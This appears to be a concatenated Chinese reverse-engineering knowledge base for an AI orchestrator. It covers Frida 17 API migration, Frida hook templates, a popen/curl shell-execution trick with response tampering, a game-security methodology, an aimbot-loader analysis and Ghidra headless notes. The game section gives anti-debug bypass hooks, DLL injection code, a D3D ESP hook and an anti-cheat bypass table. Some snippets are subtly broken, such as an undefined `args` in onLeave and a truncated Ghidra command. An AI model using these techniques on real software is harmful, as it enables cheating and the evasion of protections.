| Memory API | ✅ 无变化 | `Memory.alloc`/`readU8`/`readByteArray`/`writeU32` 等均正常 |
| Process API | ✅ 无变化 | `Process.getModuleByName`/`enumerateModules` 等均正常 |
| NativeFunction | ✅ 无变化 | 类型 `'pointer'`/`'uint'`/`'size_t'`/`'void'` 均可用 |
| Interceptor | ✅ 无变化 | `Interceptor.attach`/`detach` 均正常 |
| Script | ✅ 无变化 | `Script.runtime` 返回 `"QJS"` 或 `"V8"` |

---

## Module API（重大变化）

### ❌ 已移除：Module 静态方法

```javascript
// frida 16.x 可用，17.x 报错
Module.findExportByName(null, 'memcpy');     // ❌ TypeError
Module.getExportByName(null, 'memcpy');       // ❌ TypeError
Module.findBaseAddress('libc.so');            // ❌ TypeError
Module.enumerateExports('libc.so');           // ❌ TypeError
```

**原因**: `Module` 从静态对象变为构造函数。

### ✅ 正确用法：通过 Process 实例方法

```javascript
// 获取模块
var mod = Process.getModuleByName('libc.so');
var base = mod.baseAddress;           // NativePointer
var size = mod.size;                  // number

// 查找导出
var memcpyAddr = Process.getModuleByName('libc.so').getExportByName('memcpy');

// 枚举导出
var exports = Process.getModuleByName('libnative.so').enumerateExports();

// 查找基址
var base = Process.getModuleByName('libc.so').baseAddress;
```

### ✅ Module 构造函数的静态方法

```javascript
// Module.getGlobalExportByName 是唯一仍存在的静态方法
var addr = Module.getGlobalExportByName('malloc');
```

---

## Bridge API（重大变化）

> **Frida 17.0.0 起，Java/ObjC/Swift Bridge 不再内置到 GumJS runtime。**

| 环境 | Bridge 状态 | 原因 |
|------|-----------|------|
| `frida` CLI (REPL) | ✅ 内置 | REPL 打包了全部三个 bridge |
| `frida-trace` | ✅ 内置 | 同上 |
| Python SDK `session.create_script(js_string)` | ❌ 不可用 | bridge 不在 runtime 中，`typeof Java === "undefined"` |
| Python SDK `frida.Compiler().build(ts)` | ✅ 可用 | 编译时将 bridge 打包进 bundle |
| 纯 Native Hook（Interceptor，不需要 Bridge） | ✅ 可用 | 不依赖 bridge |

### 影响

- **PC 端 ObjC Bridge**（macOS/iOS）：同样受影响，Python SDK 需 `import ObjC from "frida-objc-bridge"`
- **移动端 Java Bridge**（Android）：同上，需 `import Java from "frida-java-bridge"`
- **纯 Native Hook**（Interceptor）：不受影响，纯 JS 字符串仍可用

### Python SDK 使用 Bridge 的方案

```typescript
// script.ts — 显式 import bridge
import ObjC from "frida-objc-bridge";  // 或 frida-java-bridge / frida-swift-bridge
```

```python
# Python 端
compiler = frida.Compiler()
bundle = compiler.build("script.ts", project_root="/tmp/project")
script = session.create_script(bundle)
script.load()
```

前置条件: 项目目录需 `npm install frida-objc-bridge`（或 `frida-java-bridge`）。Bundle 约 750KB。

### 快速判断

```
脚本是否使用了 Java / ObjC / Swift Bridge？
├── 否（纯 Interceptor / Memory / NativeFunction）→ 直接 session.create_script(js)
├── 是，且使用 frida CLI → 直接 -l script.js（bridge 内置）
└── 是，且使用 Python SDK → 必须用 frida.Compiler 编译 TypeScript
```

---

## Memory / Process / NativeFunction / Interceptor（无变化）

```javascript
// 以下全部正常，用法与 16.x 完全一致
var buf = Memory.alloc(256);
buf.writeU32(0x41414141);
var val = buf.readU8();
var bytes = buf.readByteArray(16);

Process.id;                                     // 当前 PID
Process.arch;                                   // 架构
Process.enumerateModules();                      // 枚举模块

var fn = new NativeFunction(addr, 'pointer', ['pointer', 'size_t']);

Interceptor.attach(targetAddr, {
    onEnter: function(args) { console.log("arg0=" + args[0]); },
    onLeave: function(retval) { console.log("return=" + retval); }
});
```

---

## 迁移检查清单

- [ ] 搜索 `Module.findExportByName` → 替换为 `Process.getModuleByName(mod).getExportByName(name)`
- [ ] 搜索 `Module.getExportByName` → 同上
- [ ] 搜索 `Module.findBaseAddress` → 替换为 `Process.getModuleByName(mod).baseAddress`
- [ ] 搜索 `Module.enumerateExports` → 替换为 `Process.getModuleByName(mod).enumerateExports()`
- [ ] Python SDK 中使用了 `Java`/`ObjC`/`Swift`？→ 必须走 `frida.Compiler` 编译
- [ ] Memory/Process/Interceptor/NativeFunction → 无需修改

<!-- from frida-hook-templates.md -->
# Frida Hook 脚本模板

> AI 编排器在需要 Frida Hook 脚本时按需加载。
> **Frida 脚本必须使用 `python` 运行**（需要 frida 包，安装在 venv 中）。
> 验证结果的完整决策树见 `verification-patterns.md`。本文件提供通用的 Hook 模板。

## 触发条件

- 需要拦截函数参数或返回值
- 需要读取运行时内存数据
- IDA 调试器失败后切换到 Frida 后备方案

---

## 版本兼容性说明

不同 Frida 版本的 API 有差异，以下列出常见替代方案：

| 旧 API | 替代方案 | 说明 |
|--------|---------|------|
| `Module.findBaseAddress(name)` | `Process.findModuleByName(name).base` | 更可靠，返回 Module 对象 |
| `Memory.readU32(ptr)` | `ptr.readU32()` | 直接在 NativePointer 上调用 |
| `Memory.writeU32(ptr, val)` | `ptr.writeU32(val)` | 直接在 NativePointer 上调用 |
| `Memory.patchCode(ptr, size, fn)` | `Memory.protect(ptr, size, 'rwx')` + `ptr.writeU8(val)` | `patchCode` 在某些版本可能 hang |

**建议**: 优先使用 `ptr.readXxx()` / `ptr.writeXxx()` 风格，而非 `Memory.readXxx()` 全局函数。

---

## 模板 1: 参数拦截 + 返回值读取

```python
"""Frida Hook — 拦截指定函数的参数和返回值

用法: python hook_args.py <目标程序> <函数地址(hex)> [--timeout 30]
"""

import argparse
import json
import os
import sys
import time

import frida


JS_CODE = """
'use strict';

var targetAddr = ptr(TARGET_ADDR);
var funcName = TARGET_FUNC_NAME || "target";

Interceptor.attach(targetAddr, {
    onEnter: function(args) {
        this.args = [];
        for (var i = 0; i < 4; i++) {
            try {
                this.args.push({
                    idx: i,
                    value: args[i].toInt32(),
                    valueHex: args[i].toString(),
                });
            } catch(e) {
                this.args.push({idx: i, value: "error", error: e.toString()});
            }
        }
        send({type: "enter", func: funcName, args: this.args});
    },
    onLeave: function(retval) {
        send({type: "leave", func: funcName, retval: retval.toInt32(), retvalHex: retval.toString()});
    }
});
"""


def run_hook(target_path, func_addr, func_name="target", timeout=30):
    if not os.path.isfile(target_path):
        return {"success": False, "error": f"文件不存在: {target_path}"}

    pid = frida.spawn(target_path)
    session = frida.attach(pid)

    js = JS_CODE.replace("TARGET_ADDR", str(func_addr))
    js = js.replace("TARGET_FUNC_NAME", json.dumps(func_name))

    script = session.create_script(js)

    results = []

    def on_message(message, data):
        if message["type"] == "send":
            results.append(message["payload"])
            payload = message["payload"]
            if payload["type"] == "enter":
                args_str = ", ".join(f"arg{i}={a.get('valueHex', '?')}" for i, a in enumerate(payload.get("args", [])))
                print(f"[*] 进入 {payload['func']}({args_str})")
            elif payload["type"] == "leave":
                print(f"[*] 离开 {payload['func']} → {payload.get('retvalHex', '?')}")
        elif message["type"] == "error":
            print(f"[!] JS 错误: {message['stack']}")

    script.on("message", on_message)
    script.load()
    frida.resume(pid)

    try:
        time.sleep(timeout)
    except KeyboardInterrupt:
        pass
    finally:
        try:
            session.detach()
        except Exception:
            pass
        if os.name == "nt":
            os.system(f"taskkill /PID {pid} /F >nul 2>&1")
        else:
            os.system(f"kill -9 {pid} 2>/dev/null")

    return {"success": True, "results": results, "count": len(results)}


def main():
    parser = argparse.ArgumentParser(description="Frida Hook 参数拦截")
    parser.add_argument("target", help="目标程序路径")
    parser.add_argument("address", help="函数地址（十六进制）")
    parser.add_argument("--name", default="target", help="函数名（用于日志）")
    parser.add_argument("--timeout", type=int, default=30, help="超时秒数")
    parser.add_argument("--output", "-o", help="输出 JSON 文件路径")
    args = parser.parse_args()

    result = run_hook(args.target, int(args.address, 16), args.name, args.timeout)

    output_json = json.dumps(result, indent=2, ensure_ascii=False)
    if args.output:
        os.makedirs(os.path.dirname(os.path.abspath(args.output)), exist_ok=True)
        with open(args.output, "w", encoding="utf-8") as f:
            f.write(output_json)
        print(f"\n[+] 结果已写入: {args.output}")
    else:
        print(f"\n{output_json}")


if __name__ == "__main__":
    main()
```

---

## 模板 2: 内存读取 Hook

```python
"""Frida Hook — 读取指定地址处的内存数据

用法: python hook_memory.py <目标程序> <地址(hex)> <大小> [--timeout 30]
"""

import argparse
import json
import os
import sys
import time

import frida


JS_CODE = """
'use strict';

var targetAddr = ptr(TARGET_ADDR);
var readSize = READ_SIZE;

rpc.exports = {
    readMemory: function() {
        try {
            var bytes = targetAddr.readByteArray(readSize);
            var hex = [];
            var arr = new Uint8Array(bytes);
            for (var i = 0; i < arr.length; i++) {
                hex.push(('0' + arr[i].toString(16)).slice(-2));
            }
            return {success: true, hex: hex.join(' '), size: arr.length};
        } catch(e) {
            return {success: false, error: e.toString()};
        }
    }
};

// 也可在断点处自动读取
var breakAddr = ptr(BREAK_ADDR);
if (breakAddr.compare(ptr(0)) !== 0) {
    Interceptor.attach(breakAddr, {
        onEnter: function(args) {
            try {
                var bytes = targetAddr.readByteArray(readSize);
                var arr = new Uint8Array(bytes);
                var hex = [];
                for (var i = 0; i < arr.length; i++) {
                    hex.push(('0' + arr[i].toString(16)).slice(-2));
                }
                send({type: "memory", hex: hex.join(' '), size: arr.length});
            } catch(e) {
                send({type: "error", error: e.toString()});
            }
        }
    });
}
"""


def run_memory_read(target_path, addr, size, break_addr=0, timeout=30):
    if not os.path.isfile(target_path):
        return {"success": False, "error": f"文件不存在: {target_path}"}

    pid = frida.spawn(target_path)
    session = frida.attach(pid)

    js = JS_CODE.replace("TARGET_ADDR", str(addr))
    js = js.replace("READ_SIZE", str(size))
    js = js.replace("BREAK_ADDR", str(break_addr))

    script = session.create_script(js)

    results = []

    def on_message(message, data):
        if message["type"] == "send":
            results.append(message["payload"])
            payload = message["payload"]
            if payload.get("type") == "memory":
                print(f"[*] 内存: {payload['hex'][:80]}... ({payload['size']} 字节)")
            elif payload.get("type") == "error":
                print(f"[!] 错误: {payload['error']}")

    script.on("message", on_message)
    script.load()
    frida.resume(pid)

    try:
        time.sleep(timeout)
    except KeyboardInterrupt:
        pass
    finally:
        try:
            session.detach()
        except Exception:
            pass
        if os.name == "nt":
            os.system(f"taskkill /PID {pid} /F >nul 2>&1")
        else:
            os.system(f"kill -9 {pid} 2>/dev/null")

    return {"success": True, "results": results}


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Frida 内存读取")
    parser.add_argument("target", help="目标程序路径")
    parser.add_argument("address", help="读取地址（十六进制）")
    parser.add_argument("size", type=int, help="读取字节数")
    parser.add_argument("--break-at", default="0", help="断点地址（十六进制，可选）")
    parser.add_argument("--timeout", type=int, default=30, help="超时秒数")
    args = parser.parse_args()

    result = run_memory_read(
        args.target, int(args.address, 16), args.size,
        int(args.break_at, 16) if args.break_at != "0" else 0,
        args.timeout,
    )
    print(json.dumps(result, indent=2, ensure_ascii=False))
```

---

## 模板 3: 比较函数 Hook（密码学逆向专用）

```javascript
// 注入到 Frida 的 JS 代码 — Hook memcmp/strcmp/CStringCompare 等
// 配合模板 1 的 Python 包装使用

'use strict';

// Hook memcmp — 捕获所有内存比较
var memcmp = Process.getModuleByName("libc.so").getExportByName("memcmp");
if (memcmp) {
    Interceptor.attach(memcmp, {
        onEnter: function(args) {
            this.buf1 = args[0];
            this.buf2 = args[1];
            this.size = args[2].toInt32();
        },
        onLeave: function(retval) {
            var size = Math.min(this.size, 64);
            var b1 = this.buf1.readByteArray(size);
            var b2 = this.buf2.readByteArray(size);
            send({
                type: "memcmp",
                size: this.size,
                result: retval.toInt32(),
                buf1_hex: Array.from(new Uint8Array(b1)).map(b => ('0'+b.toString(16)).slice(-2)).join(' '),
                buf2_hex: Array.from(new Uint8Array(b2)).map(b => ('0'+b.toString(16)).slice(-2)).join(' '),
            });
        }
    });
}

// Hook strcmp — 捕获字符串比较
var strcmp = Process.getModuleByName("libc.so").getExportByName("strcmp");
if (strcmp) {
    Interceptor.attach(strcmp, {
        onEnter: function(args) {
            this.s1 = args[0].readUtf8String();
            this.s2 = args[1].readUtf8String();
        },
        onLeave: function(retval) {
            send({
                type: "strcmp",
                result: retval.toInt32(),
                s1: this.s1,
                s2: this.s2,
            });
        }
    });
}
```

---

## 进程清理模板（必须遵循）

```python
import frida, time, os

pid = frida.spawn(target)
session = frida.attach(pid)
script = session.create_script(js_code)
script.load()
frida.resume(pid)

try:
    time.sleep(max_wait)
except Exception:
    pass
finally:
    try:
        session.detach()
    except Exception:
        pass
    if os.name == "nt":
        os.system(f"taskkill /PID {pid} /F >nul 2>&1")
    else:
        os.system(f"kill -9 {pid} 2>/dev/null")
```

**关键原则**:
- 超时后必须 kill 进程（GUI 程序不会自行退出）
- `session.detach()` 必须在 finally 中
- spawn + attach + resume 是标准流程，不要用 attach(pid) 直接附加到已运行进程

<!-- from frida-native-shell-tricks.md -->
# Frida Native Shell 技巧

> 在 Frida 中执行 shell 命令和 HTTP 请求的 native 方法。适用于：Java bridge 不可用或不稳定时（如 Flutter 应用、纯 native 进程）。
> 触发条件：在 Frida 脚本中需要执行外部命令或发起 HTTP 请求，但 Java bridge 报 TypeError 或 `Java.available === false`。

---

## 1. 问题：Java bridge 不稳定

在以下场景中 `Java.perform()` 内的 Java API 调用可能失败：

| 场景 | 错误 |
|------|------|
| Flutter 应用（libflutter.so） | `TypeError: not a function` |
| 纯 native 进程 | `Java.available === false` |
| Java bridge 竞态 | 间歇性 TypeError |

典型失败代码：

```javascript
// ❌ 不稳定 — 可能报 TypeError
Java.perform(function() {
    var URL = Java.use("java.net.URL");
    var conn = URL.$new("https://example.com").openConnection();
    var code = conn.getResponseCode();  // TypeError: not a function
});
```

---

## 2. 解决方案：popen + fgets

直接通过 libc 的 `popen` 执行 shell 命令，用 `fgets` 读取输出。完全绕过 Java bridge。

### 2.1 完整代码模板

```javascript
// frida_native_shell.js — Native shell 工具函数
// 适用于 Frida CLI 和 Python SDK

// 初始化 libc 函数
var libc = Process.getModuleByName("libc.so");
var popenPtr = libc.getExportByName("popen");
var pclosePtr = libc.getExportByName("pclose");
var fgetsPtr = libc.getExportByName("fgets");

var popen = new NativeFunction(popenPtr, 'pointer', ['pointer', 'pointer']);
var pclose = new NativeFunction(pclosePtr, 'int', ['pointer']);
var fgets = new NativeFunction(fgetsPtr, 'pointer', ['int', 'int', 'pointer']);

/**
 * 执行 shell 命令并返回输出
 * @param {string} cmd - shell 命令
 * @param {number} [bufSize=4096] - 读取缓冲区大小
 * @returns {string} 命令输出（所有行合并）
 */
function shellExec(cmd, bufSize) {
    bufSize = bufSize || 4096;
    var cmdBuf = Memory.allocUtf8String(cmd);
    var modeBuf = Memory.allocUtf8String("r");
    
    var fp = popen(cmdBuf, modeBuf);
    if (fp.isNull()) {
        return "[ERROR] popen failed for: " + cmd;
    }
    
    var result = "";
    var lineBuf = Memory.alloc(bufSize);
    
    while (true) {
        var line = fgets(lineBuf, bufSize, fp);
        if (line.isNull()) break;
        result += lineBuf.readUtf8String();
    }
    
    pclose(fp);
    return result;
}

/**
 * 发起 HTTP GET 请求并返回响应体
 * 使用 curl 命令实现
 * @param {string} url - 目标 URL
 * @param {object} [opts] - 选项
 * @param {number} [opts.timeout=10] - 超时秒数
 * @returns {string} HTTP 响应体
 */
function httpGet(url, opts) {
    opts = opts || {};
    var timeout = opts.timeout || 10;
    var cmd = 'curl -s --max-time ' + timeout;
    
    if (opts.proxy) {
        cmd += ' --proxy ' + opts.proxy;
    }
    
    // 忽略证书错误（MITM 场景）
    cmd += ' -k';
    cmd += ' "' + url + '"';
    
    return shellExec(cmd);
}

// 使用示例
console.log("[*] Testing native shell...");
var output = shellExec("whoami");
console.log("[*] whoami: " + output.trim());

var response = httpGet("https://httpbin.org/get");
console.log("[*] HTTP GET response: " + response.substring(0, 200));
```

### 2.2 在 MITM 响应篡改中使用

```javascript
// 在 read() Hook 中篡改响应
Interceptor.attach(readPtr, {
    onLeave: function(retval) {
        if (retval.toInt32() <= 0) return;
        
        var data = this.buf.readUtf8String(retval.toInt32());
        // 检测到目标响应
        if (data && data.indexOf('"text"') !== -1) {
            // 用 curl 获取原始响应并篡改
            var origResponse = httpGet("https://api.target.com/data");
            var modifiedResponse = origResponse.replace(
                /"text"\s*:\s*"[^"]*"/,
                '"text": "tampered content"'
            );
            
            // 写回篡改后的响应
            var newBuf = Memory.allocUtf8String(modifiedResponse);
            this.buf.writeUtf8String(modifiedResponse);
            retval.replace(modifiedResponse.length);
            console.log("[+] Response tampered!");
        }
    }
});
```

---

## 3. 性能与安全注意事项

| 注意项 | 说明 |
|--------|------|
| 缓冲区大小 | 默认 4096，对于大输出需增大 `bufSize` |
| 命令注入 | `shellExec` 参数不要拼接用户可控输入 |
| 线程安全 | `popen` 在 Frida 的 JS 线程中执行，不会阻塞目标进程 |
| 超时 | curl 的 `--max-time` 防止卡死，默认 10 秒 |
| 编码 | 输出按 UTF-8 读取，非 UTF-8 会截断 |

---

## 4. 与其他知识库的关系

- Frida Hook 原则：`frida-hook-templates.md`（PC 端模板）或 `frida-hook-templates.md`（通用模板）
- MITM 方案选型（移动端）：`skill-android/references/mitm-methodology.md`
- Flutter SSL bypass（移动端）：`skill-android/references/flutter-ssl-bypass.md`

<!-- from game-security-methodology.md -->
# 游戏安全方法论

> 游戏逆向、反作弊绕过、内存分析系统化流程

## 一、环境准备

### 1.1 工具链
| 工具 | 用途 |
|------|------|
| Cheat Engine | 内存扫描、指针链追踪 |
| x64dbg | 调试、断点、Patch |
| Frida | 动态 Hook、内存读写 |
| IDA/Ghidra | 静态分析 |
| ReClass.NET | 内存结构重建 |

### 1.2 反反调试
```javascript
// Frida 绕过常见反调试
// 1. 绕过 IsDebuggerPresent
Interceptor.attach(Module.findExportByName("kernel32.dll", "IsDebuggerPresent"), {
    onLeave(retval) { retval.replace(0); }
});

// 2. 绕过 NtQueryInformationProcess
Interceptor.attach(Module.findExportByName("ntdll.dll", "NtQueryInformationProcess"), {
    onEnter(args) {
        this.infoClass = args[1].toInt32();
    },
    onLeave(retval) {
        if (this.infoClass === 0) { // ProcessDebugPort
            args[2].writeInt(0);
        }
    }
});

// 3. 绕过 CheckRemoteDebuggerPresent
Interceptor.attach(Module.findExportByName("kernel32.dll", "CheckRemoteDebuggerPresent"), {
    onLeave(retval) {
        Memory.readPointer(args[1]).writeInt(0);
    }
});
```

## 二、内存扫描

### 2.1 值搜索流程
```
1. 已知值搜索: 首次搜索当前值
2. 变化过滤: 值变化时搜 "Changed"
3. 不变过滤: 值不变时搜 "Unchanged"
4. 重复: 直到剩 1-3 个地址
```

### 2.2 Frida 内存扫描
```javascript
// 扫描整数值
Process.enumerateRanges('rw-').forEach(range => {
    try {
        Memory.scan(range.base, range.size, '0A000000', {
            onMatch(address, size) {
                console.log(`Found at ${address} in ${range.base}`);
            },
            onComplete() {}
        });
    } catch(e) {}
});
```

### 2.3 指针链追踪
```python
# 指针链搜索 (CE 风格)
def find_pointer_chain(target_addr, base_regions, max_depth=3, max_offset=0x1000):
    """搜索从基址到目标地址的指针链"""
    results = []
    # ... 递归搜索实现
    return results
```

## 三、常见反作弊检测

| 反作弊 | 检测方式 | 绕过方法 |
|--------|---------|---------|
| EAC | 驱动级检测、内存扫描 | 驱动级绕过 |
| BattlEye | 进程注入、调试器检测 | 内核级隐藏 |
| VAC | 签名检测、内存校验 | 代码混淆 |
| Tencent ACE | 驱动保护、行为检测 | 云端验证绕过 |
| FairFight | 行为分析 | 参数限制 |

## 四、Hook 技术

### 4.1 DLL 注入
```cpp
// 标准 DLL 注入流程
HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
LPVOID addr = VirtualAllocEx(hProc, NULL, sizeof(dllPath), MEM_COMMIT, PAGE_READWRITE);
WriteProcessMemory(hProc, addr, dllPath, sizeof(dllPath), NULL);
CreateRemoteThread(hProc, NULL, 0, (LPTHREAD_START_ROUTINE)LoadLibraryA, addr, 0, NULL);
```

### 4.2 IAT Hook
```cpp
// 修改导入地址表
PIMAGE_IMPORT_DESCRIPTOR import = /* ... */;
for (PIMAGE_THUNK_DATA thunk = import->FirstThunk; thunk->u1.Function; thunk++) {
    if (original_func == (FARPROC)thunk->u1.Function) {
        DWORD old;
        VirtualProtect(&thunk->u1.Function, sizeof(FARPROC), PAGE_EXECUTE_READWRITE, &old);
        thunk->u1.Function = (ULONG_PTR)hook_func;
        VirtualProtect(&thunk->u1.Function, sizeof(FARPROC), old, &old);
    }
}
```

## 五、Overlay/ESP

### 5.1 D3D Hook (ESP)
```cpp
// D3D11 Present Hook
typedef HRESULT(__stdcall* PresentFn)(IDXGISwapChain*, UINT, UINT);
PresentFn oPresent;

HRESULT __stdcall hkPresent(IDXGISwapChain* pSwapChain, UINT SyncInterval, UINT Flags) {
    // 获取 back buffer
    ID3D11Texture2D* pBackBuffer;
    pSwapChain->GetBuffer(0, __uuidof(ID3D11Texture2D), (void**)&pBackBuffer);
    
    // 绘制 ESP
    // ...
    
    return oPresent(pSwapChain, SyncInterval, Flags);
}
```

<!-- from gh-loader-anti-frida-case.md -->
# GH_Loader (netease_future.exe) 完整逆向案例

网易云音乐 AI 自瞄辅助工具的 loader + DLL 注入器。本案例记录了从资源提取到 DLL 解密、从 Frida 强反调试到静态分析的完整流程。

## 文件特征

| 属性 | 值 |
|------|-----|
| 文件名 | netease_future.exe |
| 类型 | PE32+ x86-64 GUI |
| 大小 | 64.8 MB |
| .rsrc 段 | 64.5 MB (占总体 99%) |
| 编译时间 | 2026-06-05 |
| 目标进程 | cloudmusic.exe |

## 执行流程

```
1. 查找 cloudmusic.exe 进程
2. 从 RCDATA/100 解密 DLL (XOR-24, 22MB → 解密后 PE)
3. 从 RCDATA/101 读取明文归档，提取模型文件 (43MB 归档)
4. 写入共享内存 (GH_AIMBOT_ResourceDir)
5. 注入 DLL (LoadLibraryW + CreateRemoteThread)
6. DLL 启动内嵌 HTTP 服务器 (9090 端口)
```

## 资源节结构

| 资源 ID | 大小 | 内容 | 加密 |
|---------|------|------|------|
| RCDATA/100 | 22,828,032 bytes | GH_Rec_AIMBOT.dll | XOR-24 有状态加密 |
| RCDATA/101 | 42,615,276 bytes | 模型/配置文件归档 | 明文归档 |

### Resource 101 归档结构

归档内混合包含两类文件：
1. **ONNX 模型文件** — protobuf 格式，以 `0x08 0x00 0x12/0x1a` 开头（字段1 varint=0, 字段2 opset_import）
2. **AES 加密模型** — 256.aes/320.aes 完整嵌入，首 16 字节 `6b52da8e17a3db08080ae231f99f896a`

归档条目格式（逆向推断）：
```
[... 头部/校验字段 ...] [0x00 分隔符] [文件名 ASCII] [4字节 LE 大小] [数据...]
```

示例：`... 07 00 33 32 30 2e 61 65 73 1b e7 54 01 ...`
- `07` — 标志字节
- `00` — 分隔符
- `33 32 30 2e 61 65 73` — "320.aes"
- `1b e7 54 01` — 小端 0x0154e71b = 22,341,403 (文件大小)

## XOR-24 解密算法

### 密钥组成

密钥 24 字节分两部分加载（从解密函数的汇编追踪）：

```asm
; 函数内 0x61bf:
movups xmm0, xmmword ptr [rip + 0x30482]  ; 加载前16字节（指向 .rdata+0x36A48）
; ...
movabs rax, 0x99b3f18afc6642bc              ; 立即数 = 后8字节（小端 = bc4266fc8af1b399）
```

完整密钥：`7ca818b81fa4db3de4d44565fa3400c8bc4266fc8af1b399`

### 变换函数

```python
key = bytearray(initial_key)  # 24 bytes
def decrypt_byte(i):
    for j in range(24):
        key[j] = (0x25 - key[j] * 0x53) & 0xFF
    return encrypted[i] ^ key[i % 24]
```

**关键**: 每解密一字节，**全部 24 节密钥都变换一次**，不是只变换当前使用的那个字节。

### AVX 优化路径

```asm
; 当剩余字节 >= 16 时用向量化:
vpmovzxbw ymm1, xmm4      ; 扩展密钥字节到字
vpmovzxbw ymm0, xmm0      ; 扩展数据
vpmullw  ymm1, ymm1, ymm0 ; 乘 0x53
vpmovwb  xmm2, ymm1       ; 打包回字节
psubb    xmm3, xmm5, xmm2 ; 0x53 - 乘积
```

## Anti-Frida 强反调试

### 症状

```
attach → 进程存在 → 安装任何 hook → 进程瞬间崩溃/9090 停止监听
```

**确认信号**：
- 端口 9090 在 attach 后几秒内停止监听（DLL 创建的内嵌 HTTP 服务）
- 循环: 开 loader → attach → DLL 崩溃 → 重开 loader → attach → DLL 崩溃
- `Failed to attach: unexpected error allocating memory`（VirtualAllocEx 返回 0x5）
- 全量 hook 脚本比 minimal hook 崩溃更快（TypeError 累积 + hook 本身就是反调试触发点）

### 决策规则

```
Frida attach 成功但 DLL 崩溃:
  → 不是 hook 函数选错了 → 是 DLL 有强反调试
  → 2-3次不同 hook 尝试后如果都崩溃 → 立即停止 Frida
  → 不要继续尝试不同 hook 变体
  → 切换到: Python Win32 API 只读扫描 或 纯静态分析
```

### 实战记录

| 尝试 | 方法 | 结果 |
|------|------|------|
| 1 | minimal hook (仅 EVP_CipherInit_ex + AES_set_encrypt_key) | attach 后 9090 消失 |
| 2 | 全量 EVP hook (12 个函数) | TypeError + 进程崩溃 |
| 3 | 仅 CreateFileW + ReadFile + VirtualAlloc | 进程崩溃 |
| 4 | Interceptor.attach 任何一个函数 | 立即崩溃 |
| 5 | 不 hook，只用 Process.enumerateModules() | **可行** — 只读查询不触发反调试 |
| 6 | Win32 API ReadProcessMemory | **可行** — 用户态只读，不注入代码 |

**结论**: 这个 DLL 的反调试在 DLLMain 中检测 Frida agent，任何 Interceptor.attach 都会触发。只能用 Win32 API 只读操作。

## 已知明文验证

当密钥不完全确定时，用已知结构反推验证：

```python
# ONNX ModelProto 必定以 0x08 (field 1, varint) 0x00 (ir_version=0) 开头
expected = bytes([0x08, 0x00, 0x12, 0x0b])  # 假设 opset_import ~11 bytes
xor_keystream = bytes(a ^ b for a, b in zip(encrypted[:4], expected))
# 对比 xor_keystream 与 key[0:4] 经过 N 次变换后的值
```

**注意**: 因为每字节变换24次，密钥在第 N 字节处已被变换 N*24+j 次。需要逆变换或迭代验证。

## 提取成果

| 文件 | 大小 | 状态 |
|------|------|------|
| resource_100.bin (加密 DLL) | 22.8 MB | 已提取，解密需正确密钥 |
| resource_101.bin (归档) | 42.6 MB | 已提取，明文归档 |
| xor24_key.bin | 24 bytes | 从 .rdata 和代码中提取 |
| decrypted_dll.bin | 22.8 MB | 解密尝试中（key 可能不完整或算法有变体） |
| model_256.aes | 22.3 MB | 在归档内找到，AES-256 加密，密钥未知 |
| model_320.aes | 22.3 MB | 在归档内找到，AES-256 加密，密钥未知 |

## 遗留问题

1. **XOR-24 密钥验证**: 用捕获的密钥解密 resource_100 后不是 PE。可能原因：
   - 密钥捕获时已被变换（需逆变换回初始值）
   - resource_100 使用与 resource_101 不同的密钥
   - 变换函数理解有误（需更深入反汇编）

2. **AES-256 模型密钥**: 隐藏在 DLL 混淆代码中，静态无法提取。Frida 反调试阻止运行时 hook。可能方向：
   - Win32 API 只读扫描 DLL 内存找密钥派生函数的特征常量
   - 分析 loader 写入共享内存前的密钥准备逻辑
   - 在 DLL 解密完成后、加载 ONNX 前 dump 解密数据

<!-- from ghidra-headless-workflow.md -->
# Ghidra Headless 分析工作流

## 快速启动

```bash
# 设置 JAVA_HOME（Windows 上必须用反斜杠或 MSYS 路径）
export JAVA_HOME="$SCOOP/apps/corretto-jdk/current"

# 首次导入 + 自动分析 + 运行 Java 脚本
  "C:\\path\\to\\project_dir" "project_name" \
  -import "C:\\path\\to\\target.so" \
  -postScript "C:\\path\\to\\script.java" \
  -scriptPath "C:\\path\\to\\scripts_dir"

# 已有项目：重新分析（不重新导入）
  "C:\\path\\to\\project_dir" "project_name" \
  -process "target.so" \
  -noanalysis \
  -postScript "C:\\path\\to\\script.java" \
  -scriptPath "C:\\path\\to\\scripts_dir"
```

## 命令行参数

| 参数 | 说明 |
|------|------|
| `<project_dir>` | 项目目录（必须存在） |
| `<project_name>` | 项目名称 |
| `-import <file>` | 导入新文件（首次） |
| `-process <name>` | 指定已导入的文件（后续） |
| `-noanalysis` | 跳过自动分析（配合 `-process` 使用） |
| `-postScript <file.java>` | 分析后运行的 Java 脚本 |
| `-scriptPath <dir>` | 脚本搜索路径 |

## 关键坑

### 1. PyGhidra 不可用
headless 模式**只支持 Java 脚本**（`extends GhidraScript`），不支持 `.py` 脚本。
错误信息：`Ghidra was not started with PyGhidra. Python is not available`

### 2. `-max-jvm-heap` 无效
Ghidra 12.x headless 不认 `-max-jvm-heap` 参数。
控制堆大小：`export GHIDRA_JAVA_OPTS="-Xmx2G"` 或修改 `support/launch.properties`。

### 3. `-noanalysis` 后 currentProgram 为 null
单独用 `-noanalysis` 时 Ghidra 不打开程序上下文，脚本中 `currentProgram` 为 null。
必须配合 `-process "filename.so"` 指定已有项目中的文件。

### 4. 地址偏移
Ghidra 默认 image base = `0x100000`，而 `readelf` 显示 `0x0`。
转换公式：`ghidra_addr = readelf_addr + 0x100000`

### 5. getFunctionAt 按地址查找失败
由于地址偏移问题，用 `getFunctionAt(toAddr(readelf_addr))` 可能返回 null。
更可靠的方法：用 `FunctionManager.getFunctions(true)` 按名称遍历。

### 6. Java 类名必须匹配文件名
`DecompileIntegrity.java` 内必须是 `public class DecompileIntegrity`。
不匹配时报 `ClassNotFoundException`。

### 7. Ghidra API 常见拼写错误
- `getDecompiledFunction()` 不是 `depiledFunction()`
- `Reference` 在 `ghidra.program.model.symbol` 包，不在 `listing`

### 8. 内存需求
Ghidra headless 分析 11MB ELF 约需 1GB+ 堆内存。
系统空闲内存 < 1GB 时会 JVM 崩溃。

## Java 脚本模板

见 `scripts/ghidra/DecompileAll.java`

基本结构：
```java
import ghidra.app.script.GhidraScript;
import ghidra.app.decompiler.DecompInterface;
import ghidra.app.decompiler.DecompileResults;

public class MyScript extends GhidraScript {
    @Override
    public void run() throws Exception {
        DecompInterface decomp = new DecompInterface();
        decomp.openProgram(currentProgram);

        Function func = getFunctionAt(toAddr(0x123456));
        DecompileResults result = decomp.decompileFunction(func, 120, monitor);
